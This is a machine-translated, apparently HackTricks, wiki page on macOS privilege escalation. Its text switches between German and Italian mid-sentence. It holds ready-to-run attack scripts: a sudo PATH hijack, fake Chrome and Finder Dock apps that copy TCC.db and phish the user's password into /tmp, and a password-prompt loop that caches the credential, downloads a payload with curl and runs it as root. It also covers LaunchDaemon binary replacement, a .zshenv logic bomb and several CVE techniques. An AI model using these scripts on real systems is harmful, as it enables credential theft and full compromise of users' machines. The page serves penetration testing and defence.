# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Eskalation der macOS-Berechtigungen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC-Berechtigungseskalation

Wenn du nach einer TCC-Berechtigungseskalation suchst, gehe zu:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux-Privilege-Escalation

Viele Techniken zur Rechteausweitung, die Linux oder andere Unix-ähnliche Systeme betreffen, gelten auch für macOS. Siehe:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interaktion mit Benutzern

### Sudo-Hijacking

Die ursprüngliche [Sudo-Hijacking-Technik findest du im Beitrag zur Linux-Privilege-Escalation](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

macOS **behält jedoch** den **`PATH`** des Benutzers bei, wenn er **`sudo`** ausführt. Il che significa che un altro modo per realizzare questo attacco sarebbe **dirottare altri binari** che la vittima eseguirà comunque **quando esegue sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Tieni presente che è molto probabile che un utente che usa il terminale abbia **Homebrew installato**. Quindi è possibile dirottare i binari in **`/opt/homebrew/bin`**.

### Dock-Impersonation

Con un po' di **ingegneria sociale** potresti **spacciarti, per esempio, per Google Chrome** nel Dock ed eseguire in realtà il tuo script:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Einige Vorschläge:

- Controlla nel Dock se è presente Chrome e, in tal caso, **rimuovi** quella voce e **aggiungi** la voce di Chrome **falsa** **nella stessa posizione** nell'array del Dock.

<details>
<summary>Skript zur Chrome-Dock-Impersonation</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Einige Vorschläge:

- **Non puoi rimuovere Finder dal Dock**, quindi, se vuoi aggiungerlo al Dock, puoi mettere il Finder falso accanto a quello vero. Per farlo, devi **aggiungere la voce del Finder falso all'inizio dell'array del Dock**.
- Un'altra opzione è non inserirlo nel Dock e limitarsi ad aprirlo: «Finder chiede di controllare Finder» non è poi così strano.
- Un'altra opzione per **ottenere i privilegi di root senza chiedere** la password, mostrando una finestra orribile, è far sì che Finder chieda davvero la password per eseguire un'azione con privilegi elevati:
  - Finder auffordern, eine neue **`/etc/pam.d`** -Datei **`sudo`** dorthin zu kopieren (im Dialog zur Passworteingabe steht dann „Finder möchte sudo kopieren“)
  - Chiedi a Finder di copiare un nuovo **plugin di autorizzazione** (puoi controllare il nome del file in modo che la richiesta della password indichi «Finder vuole copiare Finder.bundle»)

<details>
<summary>Skript zur Finder-Dock-Impersonation</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Phishing über Passwortabfrage + Wiederverwendung von sudo

Il malware abusa spesso dell’interazione dell’utente per **acquisire una password abilitata a sudo** e riutilizzarla a livello di codice. Un flusso comune:

1. Identificare l’utente connesso con `whoami`.
2. **Ripetere le richieste della password** finché `dscl . -authonly "$user" "$pw"` non restituisce esito positivo.
3. Memorizzare nella cache la credenziale (ad es. `/tmp/.pass`) e avviare azioni con privilegi usando `sudo -S` (password tramite stdin).

Esempio di catena minima:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

La password sottratta può quindi essere riutilizzata per **rimuovere la quarantena di Gatekeeper con `xattr -c`**, copiare LaunchDaemon o altri file con privilegi ed eseguire ulteriori fasi senza interazione.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Convalida delle password acquisite tramite PAM

Una richiesta di password dall’aspetto nativo con campo di testo sicuro può raccogliere una password candidata dell’account e convalidarla nel processo tramite PAM, invece di avviare `dscl`, `security` o `osascript`. Il chiamante avvia una transazione PAM con `pam_start`, fornisce la password candidata tramite una callback di conversazione, chiama `pam_authenticate` e chiude la transazione con `pam_end`. Un controllo non riuscito può riportare al campo della password; un controllo riuscito conferma la password senza avviare un processo di verifica separato. La sola autenticazione PAM **non** eleva i privilegi del chiamante né lo autorizza a eseguire operazioni con privilegi.<sup>[[9]](#references)[[10]](#references)</sup>

Se le password di accesso e del Portachiavi coincidono, la password acquisita può anche essere utilizzabile per operazioni che richiedono la password attuale del Portachiavi; vedi [Vincoli degli ACL e degli elenchi di partizioni del Portachiavi](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Vettori più recenti specifici di macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Deprecato, ma `AuthorizationExecuteWithPrivileges` è ancora utilizzabile

`AuthorizationExecuteWithPrivileges` è stato deprecato nella versione 10.7, ma **funziona ancora su Sonoma/Sequoia**. Molti programmi di aggiornamento commerciali richiamano `/usr/libexec/security_authtrampoline` con un percorso non attendibile. Se il binario di destinazione è scrivibile dall’utente, puoi inserire un trojan e sfruttare la richiesta legittima:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Combina questa tecnica con i **trucchi di camuffamento descritti sopra** per mostrare una finestra di dialogo per la password credibile.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Analisi degli helper con privilegi / XPC

Molte vulnerabilità moderne di escalation dei privilegi in macOS di terze parti seguono lo stesso schema: un **LaunchDaemon con privilegi di root** espone un **servizio Mach/XPC** da **`/Library/PrivilegedHelperTools`**, poi l’helper **non convalida il client**, lo convalida **troppo tardi** (race condition sul PID) oppure espone un **metodo con privilegi di root** che utilizza un **percorso/script controllato dall’utente**. Questa è la classe di bug alla base di molte vulnerabilità recenti degli helper nei client VPN, nei launcher di giochi e nei programmi di aggiornamento.<sup>[[2]](#references)</sup>

Checklist per un triage rapido:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Presta particolare attenzione agli helper che:

- continuano ad accettare richieste **dopo la disinstallazione** perché il job è rimasto caricato in `launchd`
- eseguono script o leggono la configurazione da **`/Applications/...`** o da altri percorsi scrivibili da utenti non root
- fare affidamento sulla convalida dei peer basata su **PID** o solo su **bundle ID** , soggetta a race condition

Per ulteriori dettagli sui bug nell’autorizzazione degli helper, consulta [questa pagina](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Percorsi del filesystem passati a una shell con privilegi di root

Un agente con privilegi di monitoraggio dei file può trasformare la normale creazione di un file in esecuzione di codice se formatta il percorso `srcFile` o `trgfile` dell'evento in un comando e lo esegue con `NSTask` come `/bin/bash -c`. Nelle versioni dell'agente macOS Proofpoint ITM 4.4.3.148–5.0.1 segnalate, il servizio FAM con privilegi di root faceva proprio questo quando OneDrive Known Folder Move (KFM) segnalava modifiche in `~/Documents` o `~/Desktop` gestite. Le virgolette doppie attorno al percorso **non** lo proteggevano: Bash continua a valutare `$(...)` e gli apici inversi all'interno delle virgolette doppie.<sup>[[11]](#references)</sup>

Per un test autorizzato, verifica che FAM venga eseguito come root e riceva eventi da una directory gestita da OneDrive KFM. Il nome file controllato deve contenere letteralmente la sintassi della shell, senza eseguirla nella shell che lo crea. Un nome file non può contenere `/`, quindi non è possibile usare come singolo nome file una sostituzione che includa un percorso. Verifica l'identità effettiva del servizio invece di dedurla dalla proprietà di un file marcatore.<sup>[[11]](#references)</sup>

**Probe con nome file non funzionante:** L'esempio seguente non crea il file previsto. Il carattere `/` nella sostituzione letterale viene trattato come separatore di percorso, non come parte di un nome file, quindi la lettura finale non può dimostrare l'esecuzione con privilegi di root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Lo stesso errore di passaggio del percorso alla shell si verificava anche durante i controlli delle etichette di Microsoft Information Protection (MIP) sui file `.docx`, `.xlsx` e `.pptx`: `OITMIPLabels.initWithFile:` costruiva un comando shell per `/usr/bin/file`, mentre `getXMLFromDoc:` ne costruiva uno per `unzip -p` e `docProps/custom.xml`. Si tratta di un'**alternativa per attivare la stessa iniezione**, non di una primitiva di exploit distinta; prima di testarla, verifica che la funzionalità di elaborazione delle etichette gestisca effettivamente il file controllato.<sup>[[11]](#references)</sup>

Per l'analisi binaria, esamina i punti di chiamata di `NSTask setLaunchPath:` nell'agente Mach-O ARM64, segui gli utilizzi della stringa `/bin/bash` e risali dagli argomenti di `NSString stringWithFormat:` ai percorsi degli eventi del filesystem o dei documenti. Usa `fs_usage` per correlare la creazione dei file, la consegna tramite FileProvider e l'elaborazione da parte del servizio. I metodi segnalati condividevano lo schema di avvio della shell; per le nozioni di base sull'analisi, consulta [ispezione delle app macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Ereditarietà dell’ambiente degli script di PackageKit (CVE-2024-27822)

Fino alla correzione da parte di Apple in **Sonoma 14.5**, **Ventura 13.6.7** e **Monterey 12.7.5**, le installazioni avviate dall’utente tramite **`Installer.app`** / **`PackageKit.framework`** potevano eseguire **gli script PKG come root nell’ambiente dell’utente corrente**. Ciò significa che un pacchetto che usa **`#!/bin/zsh`** avrebbe caricato il file **`~/.zshenv`** dell’aggressore ed eseguito il suo contenuto come **root** quando la vittima installava il pacchetto.<sup>[[3]](#references)</sup>

È particolarmente interessante come **bomba logica**: basta ottenere un punto d’appoggio nell’account dell’utente e disporre di un file di avvio della shell scrivibile, quindi attendere che l’utente esegua un qualsiasi programma di installazione vulnerabile basato su **zsh** . In genere questo **non** si applica alle distribuzioni **MDM/Munki** , perché vengono eseguite nell’ambiente dell’utente root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Per un approfondimento sugli abusi specifici dei programmi di installazione, consulta anche [questa pagina](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Collisione della destinazione di installazione tramite `.localized`

Alcuni programmi di installazione di terze parti registrano un LaunchDaemon di root il cui eseguibile è indicato con un percorso fisso all’interno di `/Applications/Target.app`. Se un aggressore riesce a creare per primo quel bundle con un **identificatore di bundle diverso**, Installer può conservare il clone e collocare l’app reale in `/Applications/Target.localized/Target.app`. Il daemon continua a puntare al percorso originale. Di conseguenza, un eseguibile controllato dall’aggressore all’interno del bundle clone può essere eseguito in seguito come root.<sup>[[8]](#references)</sup>

Le condizioni preliminari importanti sono:<sup>[[8]](#references)</sup>

1. L’aggressore può creare o controllare il percorso previsto dell’applicazione.
2. Il pacchetto non rimuove il bundle in conflitto.
3. Il processo privilegiato usa un percorso codificato all’interno di quel bundle.
4. L’utente o un flusso di lavoro MDM installa il pacchetto e registra il processo.

Cerca i bundle spostati, quindi esamina le destinazioni dei LaunchDaemon usando il ciclo di enumerazione nella sezione successiva:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Un programma di installazione più sicuro determina la posizione finale del bundle e mantiene gli eseguibili privilegiati in una posizione di proprietà di root, come `/Library/PrivilegedHelperTools`. Dovrebbe inoltre verificare la proprietà e la firma del codice prima di registrare o avviare il processo.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Dirottamento di una destinazione LaunchDaemon scrivibile

Un plist di LaunchDaemon può essere di proprietà di root, mentre la voce `Program` o la prima voce di `ProgramArguments` punta a una directory scrivibile dall’utente. Controlla l’**intero percorso**, non solo i permessi dell’eseguibile. Se la directory padre è scrivibile, un aggressore potrebbe rinominare un eseguibile di proprietà di root e creare un sostituto nello stesso percorso. Il sostituto verrà eseguito come root al successivo avvio del processo. Basta un riavvio o un normale riavvio del servizio. L’attaccante non ha bisogno di autorizzazioni per eseguire `launchctl bootstrap` nel dominio di sistema.<sup>[[7]](#references)</sup>

Enumerare prima ogni obiettivo e il relativo genitore diretto:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Se il file o il suo genitore è scrivibile, conservare il binario originale e sostituire il percorso con un payload eseguibile. Quindi attendere il riavvio del daemon già caricato.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Race sui puntatori alle credenziali SMR di XNU (CVE-2025-24118)

Il percorso vulnerabile `kauth_cred_proc_update` aggiornava `proc_ro.p_ucred` con l’API non atomica `zalloc_ro_mut`, mentre i lettori SMR caricavano il puntatore senza lock. Il trigger pubblico usa un binario setgid preparato appositamente. Un thread alterna gli ID di gruppo reali ed effettivi, mentre un altro esegue ripetutamente una chiamata di sistema come `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Consideratelo una **primitiva di race condition**, non un exploit root pronto all’uso. La PoC pubblicata dimostra la corruzione di un puntatore alle credenziali, che spesso termina con un kernel panic. Il ricercatore ha riprodotto la corruzione solo su Intel e non ha dimostrato di poter controllare in modo deterministico l’oggetto credenziali risultante. In macOS 15.3, Apple ha modificato l’aggiornamento in modo da usare uno scambio atomico del puntatore.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Elusione di SIP tramite Assistente Migrazione («Migraine», CVE-2023-32369)

Anche se avete già i privilegi di root, SIP continua a impedire le scritture nelle posizioni di sistema. La vulnerabilità **Migraine** sfrutta l’entitlement di Assistente Migrazione `com.apple.rootless.install.heritable` per avviare un processo figlio che eredita l’elusione di SIP e sovrascrive percorsi protetti (ad es., `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> La catena:

1. Ottenere i privilegi di root su un sistema in esecuzione.
2. Attivare `systemmigrationd` con uno stato appositamente creato per eseguire un binario controllato dall’attaccante.
3. Usare l’entitlement ereditato per modificare i file protetti da SIP, mantenendo le modifiche anche dopo il riavvio.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Furto di espressioni NSPredicate/XPC (classe di vulnerabilità CVE-2023-23530/23531)

Diversi daemon Apple accettano oggetti **NSPredicate** tramite XPC e convalidano solo il campo `expressionType`, che è controllabile dall’attaccante. Creando un predicato che valuta selettori arbitrari, è possibile ottenere l’**esecuzione di codice nei servizi XPC con privilegi di root/sistema** (ad es., `coreduetd`, `contextstored`). Se combinata con un’iniziale evasione della sandbox di un’app, questa tecnica consente un’**escalation dei privilegi senza richieste di conferma all’utente**. Cercare endpoint XPC che deserializzano predicati e non dispongono di un visitor robusto.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Escalation dei privilegi di root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - elusione di TCC e escalation dei privilegi tramite mount_apfs

**Qualsiasi utente** (anche senza privilegi) può creare e montare uno snapshot di Time Machine con `-o noowners` e **accedere a TUTTI i file** di quello snapshot, aggirando i controlli di proprietà sul volume attivo. L'unico privilegio necessario è che l'applicazione utilizzata (come `Terminal`) disponga dell'**Accesso completo al disco** (`kTCCServiceSystemPolicyAllfiles`).

I comandi e la spiegazione completa sono disponibili nella pagina dedicata alle elusioni di TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Informazioni sensibili

Questo può essere utile per elevare i privilegi:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Pentest Partners - 2025, l'anno degli infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: escalation dei privilegi locali in AWS Client VPN per macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: escalation dei privilegi in macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Elusione di SIP "Migraine" di Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - Una nuova classe di bug per l'escalation dei privilegi su macOS e iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Dirottamento di LaunchDaemon: escalation dei privilegi e persistenza tramite autorizzazioni insicure delle cartelle](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE su macOS tramite la directory .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: malware per macOS che si spaccia per un'app di gestione degli appunti](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync sotto la lente d'ingrandimento](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Iniezione di comandi root su macOS in Proofpoint ITM tramite FAM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
